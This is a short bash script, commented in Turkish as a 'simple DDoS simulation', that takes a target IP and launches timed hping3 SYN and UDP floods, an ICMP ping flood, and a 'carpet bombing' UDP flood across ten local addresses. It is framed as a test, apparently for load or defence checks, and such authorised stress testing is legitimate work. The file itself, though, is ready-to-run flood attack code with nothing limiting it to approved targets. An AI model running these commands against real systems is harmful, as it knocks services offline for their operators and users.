#!/bin/bash

# attack_test.sh
# Basit DDoS Simülasyon Scripti
# Kullanım: ./attack_test.sh <TARGET_IP>

TARGET=$1

if [ -z "$TARGET" ]; then
    echo "Usage: $0 <target_ip>"
    exit 1
fi

echo "[*] Target: $TARGET"

# SYN Flood Test
echo "[*] Starting SYN flood test (Port 80)..."
sudo hping3 -S -p 80 --flood $TARGET &
SYN_PID=$!
sleep 5
kill $SYN_PID
sleep 2

# UDP Flood Test
echo "[*] Starting UDP flood test (Port 53)..."
sudo hping3 --udp -p 53 --flood $TARGET &
UDP_PID=$!
sleep 5
kill $UDP_PID
sleep 2

# ICMP Flood Test
echo "[*] Starting ICMP flood test..."
ping -f -c 500 $TARGET
sleep 2

# Carpet Bombing Test (UDP Flood multiple IPs)
echo "[*] Starting Carpet Bombing UDP test (Multiple Destination IPs)..."
for ip in $(seq 1 10); do
    sudo hping3 --udp -p 5000 --flood 192.168.1.$ip &
done
sleep 5
pkill hping3
sleep 2

echo "[*] Attack simulation completed!"
